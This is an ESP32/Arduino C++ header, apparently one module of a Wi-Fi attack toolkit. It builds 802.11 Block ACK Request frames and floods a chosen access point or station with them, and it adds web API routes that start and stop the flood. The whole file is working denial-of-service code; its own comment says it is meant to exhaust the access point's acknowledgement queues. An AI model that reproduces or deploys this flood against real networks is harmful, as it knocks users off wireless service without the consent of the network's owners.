#pragma once
// mu_bar_flood.h — Multi-User Block ACK Request (MU-BAR) flood.
// Injects MU-BAR trigger frames to exhaust AP acknowledgement queues.
// Prefix: mbar_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool mbar_running = false;
static TaskHandle_t mbar_task = nullptr;
static volatile uint32_t mbar_errors = 0;
static uint8_t mbar_bssid[6];
static uint8_t mbar_sta[6];
static uint8_t mbar_ch = 0;
static uint32_t mbar_sent = 0;

static String mbar_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// Block ACK Request: control frame subtype=1000 (0x84)
static size_t mbar_build_bar(uint8_t *buf, const uint8_t *dst, const uint8_t *src, uint8_t tid) {
  uint8_t *p = buf;
  *p++ = 0x84;
  *p++ = 0x00;  // BAR control frame
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  // BAR Control: Compressed Bitmap (bit 2) + TID info
  uint16_t bar_ctrl = (uint16_t)(0x0004 | (tid << 12));
  *p++ = (uint8_t)(bar_ctrl & 0xff);
  *p++ = (uint8_t)(bar_ctrl >> 8);
  // Block ACK Starting Sequence Control
  *p++ = 0x00;
  *p++ = 0x00;
  return (size_t)(p - buf);
}

static void mbar_run(void *) {
  uint8_t frame[32];
  mbar_errors = 0;
  while (mbar_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }
    for (int tid = 0; tid < 8; tid++) {
      size_t n = mbar_build_bar(frame, mbar_sta, mbar_bssid, tid);
      esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
      if (err == ESP_OK)
        mbar_sent++;
      else if (++mbar_errors == 1)
        Serial.printf("[mu_bar] TX: %s\n", esp_err_to_name(err));
    }
    vTaskDelay(pdMS_TO_TICKS(5));
  }
  mbar_task = nullptr;
  vTaskDelete(nullptr);
}

static bool mbar_start(const String &q) {
  String bs = mbar_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    mbar_bssid[i] = (uint8_t)_b[i];
  String sta = mbar_get(q, "sta");
  if (sta.length() == 17) {
    unsigned _s[6] = {0};
    sscanf(sta.c_str(), "%x:%x:%x:%x:%x:%x", &_s[0], &_s[1], &_s[2], &_s[3], &_s[4], &_s[5]);
    for (int i = 0; i < 6; i++)
      mbar_sta[i] = (uint8_t)_s[i];
  } else {
    memset(mbar_sta, 0xff, 6);
  }
  String ch = mbar_get(q, "ch");
  if (ch.length())
    mbar_ch = ch.toInt();
  if (mbar_ch)
    esp_wifi_set_channel(mbar_ch, WIFI_SECOND_CHAN_NONE);
  mbar_sent = 0;
  mbar_errors = 0;
  mbar_running = true;
  xTaskCreate(mbar_run, "mu_bar_flood", 4096, nullptr, 5, &mbar_task);
  return true;
}

static void mbar_stop() {
  mbar_running = false;
}

static void mbar_routes() {
  extern WebServer server;
  server.on("/api/mu_bar/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("mu_bar_flood", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/mu_bar/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("mu_bar_flood");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/mu_bar/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(mbar_running ? 1 : 0) + ",\"sent\":" + String(mbar_sent) +
                    ",\"errors\":" + String(mbar_errors) + "}");
  });
}
